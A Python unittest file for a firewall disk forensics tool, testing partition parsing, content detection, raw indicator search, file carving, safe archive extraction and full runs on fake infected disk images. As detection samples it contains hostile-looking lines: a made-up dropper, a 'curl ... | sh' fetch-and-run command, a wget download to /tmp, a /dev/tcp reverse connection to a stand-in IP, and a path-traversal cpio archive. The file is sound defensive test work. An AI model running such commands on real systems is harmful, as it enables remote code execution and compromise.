"""Disk copies: partition tables, content detection, raw search and recovery on small made-up images,
and full runs of xgs_forensic.sh on fake firewall disks (these need root and run side by side)."""
import concurrent.futures
import hashlib
import io
import os
import random
import shutil
import struct
import subprocess
import unittest

import fakefw
import helpers as H
import xgs_disk as D

QUIET = ["--no-clamav", "--no-lock"]
DROPPER = ("#!/bin/sh\n# made up, deleted later\nurl=http://%s/x\nexit 0\n" % fakefw.BAD_DOMAIN).encode()


def quiet(*_):
    pass


# ---------------------------------------------------------------------- without root
class TableTests(H.TempCase):
    def image(self, name, size=8 << 20, table=None, sector=512):
        p = os.path.join(self.tmp, name)
        with open(p, "wb") as fh:
            fh.truncate(size)
        if table:
            fakefw.partition(p, table, sector)
        return p

    def read(self, path, disk="sda"):
        with open(path, "rb") as fh:
            scheme, parts = D.read_table(fh, disk, os.path.getsize(path))
        return scheme, [(p.name, p.start, p.size) for p in parts]

    def test_gpt_with_both_sector_sizes_and_a_damaged_header(self):
        want = [("nvme0n1p1", 1 << 20, 1 << 20), ("nvme0n1p5", 3 << 20, 2 << 20)]
        for sector in (512, 4096) if fakefw.able() else (512,):
            k = (1 << 20) // sector
            p = self.image("gpt%d" % sector, 16 << 20, 'label: gpt\n1: start=%d, size=%d, name="a"\n5: start=%d, size=%d\n' % (k, k, 3 * k, 2 * k), sector)
            self.assertEqual(self.read(p, "nvme0n1"), ("GPT", want))
            with open(p, "r+b") as fh:
                fh.seek(sector)
                fh.write(bytes(sector))
            self.assertEqual(self.read(p, "nvme0n1"), ("GPT (backup copy)", want))

    def test_mbr_with_logical_partitions(self):
        p = self.image("mbr", 32 << 20, "label: dos\nstart=2048, size=2048, type=83\nstart=8192, size=40960, type=5\nstart=10240, size=2048\nstart=16384, size=4096\n")
        self.assertEqual(self.read(p), ("MBR", [("sda1", 1 << 20, 1 << 20), ("sda5", 5 << 20, 1 << 20), ("sda6", 8 << 20, 2 << 20)]))

    @unittest.skipUnless(fakefw.able(), "needs a loop device")
    def test_mbr_that_counts_in_4096_byte_sectors(self):
        p = self.image("mbr4k", 32 << 20, "label: dos\nstart=1024, size=1024, type=83\nstart=3072, size=512, type=83\n", 4096)
        want = [("sda1", 4 << 20, 4 << 20), ("sda2", 12 << 20, 2 << 20)]
        with open(p, "r+b") as fh:
            self.assertEqual([(x.name, x.start, x.size) for x in D.read_table(fh, "sda", 32 << 20, 4096)[1]], want)      # recorded
            fh.seek(4 << 20)
            fh.write(b"XFSB")
        self.assertEqual(self.read(p), ("MBR", want))           # not recorded: judged by what is in the partitions
        with open(os.path.join(self.tmp, "sda.dc3dd.log"), "w") as fh:
            fh.write("device size: 1 sectors (probed)\nsector size: 4096 bytes (probed)\n")
        self.assertEqual((D.sector_size(self.tmp, "sda"), D.sector_size(self.tmp, "sdb"), D.sector_size("", "sda")), (4096, 0, 0))

    def test_header_with_numbers_that_lead_nowhere(self):
        p = self.image("ext", 4 << 20)
        fakefw.sh("mke2fs", "-q", "-F", "-t", "ext4", "-b", "4096", p)
        with open(p, "r+b") as fh:
            self.assertEqual((D.Header(fh, "ext", 0).size, D.Header(fh, "ext", 0).gone), (4 << 20, False))
            fh.seek(1024 + 96)
            fh.write(struct.pack("<I", D.le(D.at(fh, 1024 + 96, 4), 0, 4) | 0x80))
            fh.seek(1024 + 254)
            fh.write(struct.pack("<H", 64))
            for block in (fakefw.file_entry(), b"\xff" * 4096):     # beyond what a file can have, and beyond what a number can hold
                fh.seek(4096)
                fh.write(block)
                fh.flush()
                self.assertTrue(D.Header(fh, "ext", 0).gone)
            self.assertEqual(D.at(fh, -1, 4) + D.at(fh, 1 << 62, 4) + D.at(fh, 1 << 70, 4), b"")

    def test_no_table_and_an_endless_chain(self):
        self.assertEqual(self.read(self.image("none", 1 << 20)), ("none", [("sda", 0, 1 << 20)]))
        p = self.image("loop")
        entry = struct.pack("<B3sB3sII", 0, b"", 5, b"", 100, 100)
        with open(p, "r+b") as fh:      # an extended partition that points at itself
            fh.write(bytes(446) + entry + bytes(48) + b"\x55\xaa")
            fh.seek(100 * 512)
            fh.write(bytes(446) + struct.pack("<B3sB3sII", 0, b"", 0x83, b"", 1, 1) + struct.pack("<B3sB3sII", 0, b"", 5, b"", 0, 5) + bytes(32) + b"\x55\xaa")
            fh.write(b"\x55\xaa" * 256)
        self.assertLessEqual(len(self.read(p)[1]), 128)

    def test_content(self):
        rnd = random.Random(1)
        cases = {"empty": bytes(1 << 20), "encrypted": rnd.getrandbits(8 << 20).to_bytes(1 << 20, "little"), "luks": b"LUKS\xba\xbe\0\1", "squashfs": b"hsqs", "gzip": b"\x1f\x8b\x08",
                 "lvm": bytes(512) + b"LABELONE", "swap": bytes(4086) + b"SWAPSPACE2", "xfs": b"XFSB", "raid": bytes(4096) + b"\xfc\x4e\x2b\xa9", "unknown": b"some text " * 100000}
        for kind, data in cases.items():
            self.assertEqual(D.identify(io.BytesIO(data.ljust(1 << 20, b"\0")), 0, 1 << 20)[0], kind, kind)
        for fs in ("ext2", "ext4"):
            p = self.image(fs, 4 << 20)
            fakefw.sh("mke2fs", "-q", "-F", "-t", fs, p)
            with open(p, "rb") as fh:
                self.assertEqual(D.identify(fh, 0, 4 << 20), ("ext", fs))


class SearchTests(H.TempCase):
    def search(self, data, values, piece):
        img, plist = os.path.join(self.tmp, "img"), os.path.join(self.tmp, "plist")
        with open(img, "wb") as fh:
            fh.write(data)
        with open(plist, "w") as fh:
            fh.write("\n".join(values) + "\n")
        return [(o, v) for o, v, _, _ in D.raw_matches(img, plist, max(map(len, values)), quiet, piece)]

    def test_every_position_around_a_piece_border(self):
        value, piece = "bad.example.com", 4096
        for shift in range(-20, 6):
            data = bytearray(3 * piece)
            data[piece - 1 + shift:piece - 1 + shift + len(value)] = value.encode()
            self.assertEqual(self.search(data, [value, "other.example.net"], piece), [(piece - 1 + shift, value)], shift)

    def test_whole_words_any_case_and_overlaps(self):
        data = b"\0x-bad.example.com bad.example.com.au? BAD.Example.com:80 \0/var/run/goat.pid\0/run/goat.pid\0 notbad.example.com".ljust(20000, b"\0")
        got = self.search(data, ["bad.example.com", "/run/goat.pid", "/var/run/goat.pid"], 4096)
        self.assertEqual([(v, bytes(data[o:o + len(v)]).lower()) for o, v in got], [(v, v.encode()) for v in (
            "bad.example.com", "bad.example.com", "/var/run/goat.pid", "/run/goat.pid")])

    def test_recovery_of_deleted_files(self):
        with open(shutil.which("true"), "rb") as fh:
            elf = fh.read()
        text = b"#!/bin/sh\necho made up\n"
        data = bytearray(4 << 20)
        for off, blob in ((8192, elf), (1 << 20, text), ((1 << 20) + 4096, text), (2 << 20, b"#!/bin/sh"), ((2 << 20) + 512, text), (3 << 20, elf[:4096] + bytes(100))):
            data[off:off + len(blob)] = blob
        img, out, rows = os.path.join(self.tmp, "carve"), os.path.join(self.tmp, "out"), []
        os.makedirs(out)
        with open(img, "wb") as fh:
            fh.write(data)
        known = {hashlib.sha256(text + b"x").hexdigest(): "/x"}
        n = D.carve(img, "sda", [(4096, 3 << 20, 4096), (3 << 20, (3 << 20) + 8192, 4096)], out, known, rows)
        self.assertEqual([(r[2], r[3]) for r in rows], [(8192, "elf"), (1 << 20, "script"), (3 << 20, "elf")])
        self.assertEqual(rows[0][5], hashlib.sha256(elf).hexdigest())       # whole, to the last byte
        self.assertTrue(rows[2][6].startswith("cut off"))
        self.assertEqual(n, {"saved": 3, "same": 1, "limit": 0})

    def test_hostile_archive_stays_in_its_folder(self):
        def entry(name, mode, body=b"", links=1):
            raw = name.encode() + b"\0"
            h = b"070701" + b"".join(b"%08x" % x for x in (7, mode, 0, 0, links, 0, len(body), 0, 0, 0, 0, len(raw), 0)) + raw
            return h + bytes(-len(h) % 4) + body + bytes(-len(body) % 4)
        dest = os.path.join(self.tmp, "a", "b")
        os.makedirs(dest)
        fh = io.BytesIO(entry("../../up", 0o100644, b"x") + entry("/abs/file", 0o100644, b"y") + entry("link", 0o120777, b"/etc") + entry("link/passwd", 0o100644, b"z") +
                        entry("dev/null", 0o020666) + entry("ok", 0o104755, b"o") + entry("TRAILER!!!", 0))
        D.extract_cpio(fh, dest)
        found = sorted(os.path.relpath(os.path.join(d, n), dest) for d, _, fs in os.walk(dest) for n in fs)
        self.assertEqual(found, ["abs/file", "link/passwd", "ok"])
        self.assertEqual(os.listdir(self.tmp).count("up"), 0)
        self.assertFalse(os.path.islink(os.path.join(dest, "link")))
        with self.assertRaises(EOFError):
            D.extract_cpio(io.BytesIO(entry("ok", 0o100644, b"o" * 100)[:-50]), dest)


# ---------------------------------------------------------------------- full runs
@unittest.skipUnless(fakefw.able(), "needs root, namespaces and busybox")
class DiskRuns(H.TempCase):
    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        t = cls.tmp
        with open(os.path.join(H.ROOT, "xgs_collect.sh")) as fh:
            collector = fh.read()
        trees = {n: fakefw.build(os.path.join(t, "fw_" + n), n != "clean") for n in ("clean", "bad", "nested")}
        hw = fakefw.in_firewall(trees["clean"].root, collector, ["XC_NONCE=abcdefgh", "XC_MODE=hardware"])
        with open(trees["bad"].p("scripts/part01.sh"), "rb") as fh:
            gone = {"old_dropper.sh": DROPPER, "copy.sh": fh.read()}       # one more is a copy of a file that still exists
        # a second system, kept as an image inside the first one's /content-like folder
        inner = os.path.join(t, "inner")
        os.makedirs(inner + "/etc")
        shutil.copytree(trees["clean"].p("scripts"), inner + "/scripts")
        for d in ("bin", "usr", "lib"):
            os.makedirs(os.path.join(inner, d))
        with open(inner + "/scripts/note.sh", "w") as fh:
            fh.write("#!/bin/sh\ncurl -s http://192.0.2.9/b | sh\n")
        fakefw.ext4(inner, trees["nested"].p("var/firmware.img"), 6, 1024)
        images = {"clean": ("clean", "plain", None, "gpt", 512), "bad": ("bad", "plain", gone, "gpt", 512), "initrd": ("bad", "initrd", gone, "dos", 512),
                  "noroot": ("clean", "noroot", None, "gpt", 512), "big": ("bad", "plain", gone, "gpt", 4096), "nested": ("nested", "plain", None, "gpt", 512)}
        p = lambda n: os.path.join(t, n)  # noqa: E731
        with concurrent.futures.ThreadPoolExecutor(4) as pool:
            for j in [pool.submit(fakefw.disk, trees[tree].root, p(n + ".img"), p("w_" + n), layout, dele, scheme, sector)
                      for n, (tree, layout, dele, scheme, sector) in images.items()]:
                j.result()
        fakefw.hidden_disk(trees["clean"].root, p("hidden.img"), p("w_hidden"))
        fakefw.stick_folder(p("s_hidden"), p("hidden.img"), hw, compress=True)
        with open(p("s_hidden/sda.dc3dd.log"), "w") as fh:
            fh.write("sector size: 4096 bytes (probed)\n")
        shutil.copyfile(p("hidden.img"), p("damaged.img"))
        r = random.Random(5)
        with open(p("damaged.img"), "r+b") as fh:
            for _ in range(1500):
                fh.seek(r.randrange(300, os.path.getsize(p("damaged.img")) // 4096) * 4096)
                fh.write(r.getrandbits(8 * 4096).to_bytes(4096, "little"))
        with open(p("dark.img"), "wb") as fh:
            fh.write(random.Random(3).getrandbits(8 << 23).to_bytes(8 << 20, "little"))
        fakefw.stick_folder(p("s_clean"), p("clean.img"), hw)
        fakefw.stick_folder(p("s_bad"), p("bad.img"), hw, compress=True)
        fakefw.stick_folder(p("s_changed"), p("clean.img"), hw, status="incomplete")
        with open(p("s_changed/sda.img"), "r+b") as fh:       # one byte in free space at the end
            fh.seek(-100, 2)
            fh.write(b"x")
        fakefw.stick_folder(p("s_cut"), p("bad.img"), hw, compress=True, status="incomplete")       # the stick was full
        os.truncate(p("s_cut/sda.img.zst"), os.path.getsize(p("s_cut/sda.img.zst")) * 3 // 5)
        with open(p("nothing.img.zst"), "wb") as fh:
            fh.write(b"not a compressed image")
        # the stick itself: a partition named XGSDATA with two copies, the newer one last
        both = p("both")
        fakefw.stick_folder(both + "/evidence/XGS2100_OLD_20250101T000000Z", p("bad.img"), hw, compress=True)
        fakefw.stick_folder(both + "/evidence/XGS2100_NEW_20250201T000000Z", p("clean.img"), hw, compress=True)
        for i, n in enumerate(("OLD", "NEW")):
            e = "%s/evidence/XGS2100_%s_2025%02d01T000000Z/evidence.txt" % (both, n, i + 1)
            os.utime(e, (fakefw.OLD + i, fakefw.OLD + i))
        with open(p("stick.img"), "wb") as fh:
            fh.truncate(64 << 20)
        fakefw.sh("mke2fs", "-q", "-F", "-t", "ext4", "-L", "XGSDATA", "-d", both, p("stick.img"))
        cls.loop = fakefw.loop(cls, p("stick.img"))
        cls.stick_before = fakefw.digest(p("stick.img"))
        with open(p("mine.txt"), "w") as fh:
            fh.write(fakefw.digest(trees["bad"].p("tmp/.x.sh")) + "\n" + fakefw.digest(trees["bad"].p("scripts/part02.sh")) + "\n")
        for n, text in (("clam", "for t; do case $t in /*) echo \"$t/scripts/part01.sh: Made.Up-1 FOUND\" ;; esac; done; exit 1"),
                        ("clam_broken", "echo 'LibClamAV Error: made up: no signatures' >&2; exit 2")):
            os.makedirs(p(n + "_bin"))
            with open(p(n + "_bin/clamscan"), "w") as fh:
                fh.write("#!/bin/sh\n[ \"$1\" != --version ] || { echo 'ClamAV test'; exit 0; }\n%s\n" % text)
            os.chmod(p(n + "_bin/clamscan"), 0o755)
        cls.runs = {"clean": cls.forensic("clean", "--usb", p("s_clean"))}      # first: others compare with it
        plans = {
            "bad": ["--usb", p("s_bad"), "--ioc", p("mine.txt")],
            "initrd": ["--image", p("initrd.img")],
            "noroot": ["--image", p("noroot.img")],
            "hidden": ["--usb", p("s_hidden")],
            "dark": ["--image", p("dark.img")],
            "damaged": ["--image", p("damaged.img")],
            "big": ["--image", p("big.img"), "--no-carve"],
            "nested": ["--image", p("nested.img")],
            "changed": ["--usb", p("s_changed")],
            "cut": ["--usb", p("s_cut"), "--no-carve"],
            "useless": ["--image", p("nothing.img.zst")],
            "stick": ["--usb", cls.loop],
            "two_disks": ["--image", p("clean.img"), "--image", p("noroot.img"), "--skip-verify"],
            "root": ["--root", trees["bad"].root],
            "clam": ["--root", trees["clean"].root],
            "clam_broken": ["--root", trees["clean"].root],
            "baseline": ["--image", p("bad.img"), "--baseline", os.path.join(t, "cases", "clean")],
        }
        with concurrent.futures.ThreadPoolExecutor(4) as pool:
            jobs = {n: pool.submit(cls.forensic, n, *a) for n, a in plans.items()}
            for n, j in jobs.items():
                cls.runs[n] = j.result()

    @classmethod
    def forensic(cls, name, *args):
        env = dict(os.environ)
        quiet = QUIET
        if name.startswith("clam"):     # a stand-in for ClamAV, which "finds" one file, or fails for want of signatures
            quiet = ["--no-lock"]
            env["PATH"] = os.path.join(cls.tmp, name + "_bin") + ":" + env["PATH"]
        return subprocess.run(["bash", H.FORENSIC, "-c", name, "-o", os.path.join(cls.tmp, "cases"), "--work", os.path.join(cls.tmp, "work")] + list(args) + quiet, env=env,
                              stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, universal_newlines=True, timeout=200)

    def result(self, name, rc=0):
        run = self.runs[name]
        self.assertEqual(run.returncode, rc, run.stdout[-3000:])
        self.assertEqual(H.run_cli("verify", os.path.join(self.tmp, "cases", name))[0], 0)
        res = H.load_result(os.path.join(self.tmp, "cases", name, "analysis"))
        self.assertEqual(res["errors"], [])
        for f in res["findings"]:       # everything is named by its place on the firewall, never by where it was mounted
            for text in [f["title"], f["subject"]] + [e.get("text", "") for e in f["evidence"]]:
                self.assertNotIn("xgs_work", text)
                self.assertNotIn(self.tmp, text)
        return res

    def read(self, name, rel):
        with open(os.path.join(self.tmp, "cases", name, rel), encoding="utf-8", errors="replace") as fh:
            return fh.read()

    def places(self, name):
        return {r.split("\t")[1]: r.split("\t")[5] for r in self.read(name, "disk/partitions.tsv").splitlines()[1:]}

    INFECTED = {"CMD-PIPE", "HOSTS-SOPHOS", "FILE-TWIN", "FILE-NAME-IOC", "LOG-COMMAND", "LOG-SSH-PUBLIC", "RAW-IOC", "YARA"}

    def test_clean_disk(self):
        res = self.result("clean")
        self.assertEqual([f["title"] for f in res["findings"] if f["severity"] in ("CRITICAL", "HIGH", "MEDIUM")], [])
        self.assertEqual(self.places("clean"), {"sda1": "/boot", "sda2": "/", "sda3": "/conf", "sda4": "/var", "sda5": "encrypted", "sda6": "swap"})
        self.assertEqual((res["device"]["model"], res["device"]["serial"]), ("XGS2100", "X21000TESTTEST1"))
        self.assertIn(fakefw.CLEAN_VERSION, res["device"]["firmware"])
        self.assertNotIn("kernel", res["device"])           # that would be the workstation's
        self.assertIn("UEFI firmware volumes", res["inventory"])

    def test_infected_disk(self):
        res = self.result("bad")
        self.assertEqual((self.INFECTED | {"FILE-IOC", "VULN"}) - H.rules_of(res), set())
        self.assertEqual(len([t for t in H.titles(res, "FILE-IOC") if "part02.sh" in t]), 1)
        # the deleted script is recovered, byte for byte; the deleted copy of an existing file is not kept twice
        rows = [r.split("\t") for r in self.read("bad", "carved/index.tsv").splitlines()[1:]]
        self.assertIn(hashlib.sha256(DROPPER).hexdigest(), [r[5] for r in rows])
        self.assertNotIn(hashlib.sha256(b"#!/bin/sh\n# made-up script 1\nexit 0\n").hexdigest(), [r[5] for r in rows])
        hits = [r.split("\t") for r in self.read("bad", "disk/raw_hits.tsv").splitlines()[1:]]
        self.assertTrue([h for h in hits if h[2] == fakefw.BAD_DOMAIN and h[3] == "free space of sda4" and "url=http://" in h[4]], hits)

    def test_system_files_in_an_archive(self):
        res = self.result("initrd")
        self.assertEqual(self.INFECTED - H.rules_of(res), set())
        self.assertEqual(self.places("initrd")["initrd1_file1"], "/")
        self.assertEqual({k: v for k, v in self.places("initrd").items() if v != "/"},
                         {"initrd1": "/boot", "initrd2": "/conf", "initrd3": "/var", "initrd5": "encrypted", "initrd6": "swap"})

    def test_4096_byte_sectors(self):
        res = self.result("big")
        self.assertEqual((self.INFECTED - {"YARA"}) - H.rules_of(res), set())
        self.assertEqual(self.places("big")["big2"], "/")
        self.assertEqual(len(self.read("big", "carved/index.tsv").splitlines()), 1)        # --no-carve

    def test_image_inside_a_partition(self):
        res = self.result("nested")
        self.assertIn("/nested4_file1", self.places("nested").values())
        self.assertTrue([f for f in res["findings"] if any("192.0.2.9" in e.get("text", "") for e in f["evidence"]) or "/nested4_file1/scripts" in f["subject"] + f["title"]],
                        [f["title"] for f in res["findings"]])

    def test_file_systems_outside_the_partition_table(self):
        res = self.result("hidden")
        self.assertEqual({k: v for k, v in self.places("hidden").items() if k != "sda2"}, {
            "sda1": "/boot", "sda_unlisted1": "/", "sda_unlisted2": "/content", "sda_unlisted3": "/sda_unlisted3", "sda_unlisted4": "/var",
            "sda_unlisted2_file1": "/sda_unlisted2_file1"})
        rows = {r.split("\t")[1]: r for r in self.read("hidden", "disk/partitions.tsv").splitlines()}
        self.assertIn("last used as /var, last written 2024-03-09 16:00 UTC; not in the partition table", rows["sda_unlisted3"])
        listing = self.read("hidden", "collected/files/list.txt")
        for path in ("/sda_unlisted3/log/old_only.log", "/sda_unlisted2_file1/inside.txt", "/content/feeds/atp.csv", "/scripts/part01.sh"):
            self.assertIn(path, listing)
        self.assertIn("file /image.img of sda_unlisted2", self.read("hidden", "disk/signatures.tsv"))
        # every hit is named, and a block list or a check is not taken for the attack
        hits = [r.split("\t") for r in self.read("hidden", "disk/raw_hits.tsv").splitlines()[1:]]
        self.assertEqual({h[3] for h in hits}, {"file /content/hotfix/check.sh", "file /content/feeds/atp.csv", "file /var/db/atp.db"})
        self.assertEqual({f["severity"] for f in res["findings"] if f["rule"] == "RAW-IOC"}, {"INFO"})
        self.assertEqual([f["title"] for f in res["findings"] if f["severity"] in ("CRITICAL", "HIGH", "MEDIUM")], [])
        area = self.read("hidden", "disk/unread_areas.tsv").splitlines()[1:]
        self.assertTrue([a for a in area if "random-looking" in a and int(a.split("\t")[2]) >= 19 << 20], area)
        self.assertIn("look encrypted", " ".join(c["detail"] for c in res["coverage"] if c["status"] == "missing"))

    def test_disk_of_which_nothing_can_be_read(self):
        res = self.result("dark")
        self.assertTrue(res["verdict"].startswith("NOT EXAMINED"), res["verdict"])
        self.assertEqual(self.read("dark", "collected/logs/listing.txt").strip(), "")       # not the workstation's own folders

    def test_badly_damaged_disk_still_ends_with_a_report(self):
        self.result("damaged")
        self.assertNotIn("Traceback", self.read("damaged", "logs/disk_prepare.log") + self.read("damaged", "logs/disk_search.log"))
        self.assertIn("/content", self.places("damaged").values())

    def test_text_around_a_value(self):
        from xfa.checks import raw_context
        names = {"2own", ".pg.sh", ".post_mi", "/tmp/.a.pgsql"}
        for want, text, value in (
                ("used", "wget -q http://bad.example/p.sh -O /tmp/p", "bad.example"), ("used", "x=1; /bin/rm -f /tmp/2own /tmp/.pg.sh /g/.post_MI", ".post_mi"),
                ("used", "exec 3<>/dev/tcp/192.0.2.7/443", "192.0.2.7"), ("used", "id >/tmp/.a.PGSQL", "/tmp/.a.pgsql"), ("used", "/tmp/.a.PGSQL && sh /tmp/x", "/tmp/.a.pgsql"),
                ("listed", 'n=$(netstat -na | grep -c "192.0.2.6:\\|192.0.2.7:")', "192.0.2.7"), ("listed", 'l="/tmp/x.sh /tmp/2own /tmp/.pg.sh /g/.post_MI"', ".post_mi"),
                ("listed", "192.0.2.7,,C2/Generic-A,1587661738", "192.0.2.7"), ("listed", "add atp 192.0.2.7", "192.0.2.7"),
                ("alone", "bad.example", "bad.example"), ("alone", "/tmp/x.sh /tmp/2own", "2own")):
            self.assertEqual(raw_context(text, value, names), want, text)

    def test_disk_without_readable_system_files(self):
        res = self.result("noroot")
        gaps = {c["area"] for c in res["coverage"] if c["status"] == "missing"}
        self.assertIn("system files", gaps)
        self.assertTrue(res["verdict"].startswith("ONLY PARTLY EXAMINED"), res["verdict"])
        self.assertEqual(self.places("noroot"), {"noroot1": "/boot", "noroot2": "/conf", "noroot3": "/var", "noroot4": "encrypted", "noroot5": "swap"})

    def test_changed_and_incomplete_copy_is_refused_trust(self):
        res = self.result("changed", 3)
        self.assertIn("DOES NOT MATCH", self.runs["changed"].stdout)
        notes = " ".join(c["detail"] for c in res["coverage"] if c["status"] in ("partial", "missing"))
        self.assertIn("does not match the hash", notes)
        self.assertIn("not complete", notes)
        self.assertIn("match the hash taken", " ".join(c["detail"] for c in self.result("clean")["coverage"] if c["status"] == "ok"))

    def test_cut_off_copy_is_used_as_far_as_it_goes(self):
        res = self.result("cut", 3)
        notes = [c["detail"] for c in res["coverage"] if c["area"] == "disk sda"]
        self.assertTrue([n for n in notes if "cut off or damaged" in n and "could be examined" in n], notes)
        self.assertEqual({k: v for k, v in self.places("cut").items() if v in ("/", "/boot")}, {"sda1": "/boot", "sda2": "/"})
        self.assertLessEqual({"CMD-PIPE", "HOSTS-SOPHOS", "FILE-TWIN"}, H.rules_of(res))
        self.assertEqual(self.runs["useless"].returncode, 1)
        self.assertIn("could not be opened", self.runs["useless"].stdout)

    def test_stick_as_a_device(self):
        res = self.result("stick")
        self.assertIn("This stick holds 2 copies", self.runs["stick"].stdout)
        self.assertIn("XGS2100_NEW", self.read("stick", "case_info.txt"))        # the newest without asking
        self.assertEqual(H.rules_of(res, "MEDIUM"), set())
        self.assertEqual(fakefw.digest(os.path.join(self.tmp, "stick.img")), self.stick_before)
        self.assertEqual(fakefw.sh("blockdev", "--getro", self.loop).strip(), b"0")        # not left write-protected

    def test_two_disks_and_a_mounted_drive(self):
        self.assertEqual(self.places("two_disks")["noroot3"], "/noroot3")
        self.assertEqual(self.places("two_disks")["clean4"], "/var")
        self.result("two_disks")
        self.assertEqual((self.INFECTED - {"RAW-IOC"}) - H.rules_of(self.result("root")), set())

    def test_clamav_results(self):
        res = self.result("clam")
        self.assertEqual(len([t for t in H.titles(res, "CLAMAV") if "/scripts/part01.sh" in t]), 1, H.titles(res, "CLAMAV"))
        res = self.result("clam_broken")
        self.assertIn("ClamAV did not finish", self.runs["clam_broken"].stdout)
        self.assertEqual([c["status"] for c in res["coverage"] if c["area"] == "ClamAV"], ["missing"])

    def test_comparison_with_the_clean_disk(self):
        res = self.result("baseline")
        self.assertLessEqual({"BASE-NEWFILE", "BASE-FILE", "BASE-JOB"}, H.rules_of(res))

    def test_nothing_is_left_behind(self):
        with open("/proc/self/mountinfo") as fh:
            self.assertNotIn("xgs_work", fh.read())
        self.assertNotIn(self.tmp + "/s_", fakefw.sh("losetup", "-a").decode())
        self.assertEqual(os.listdir(os.path.join(self.tmp, "work")), [])


if __name__ == "__main__":
    unittest.main()
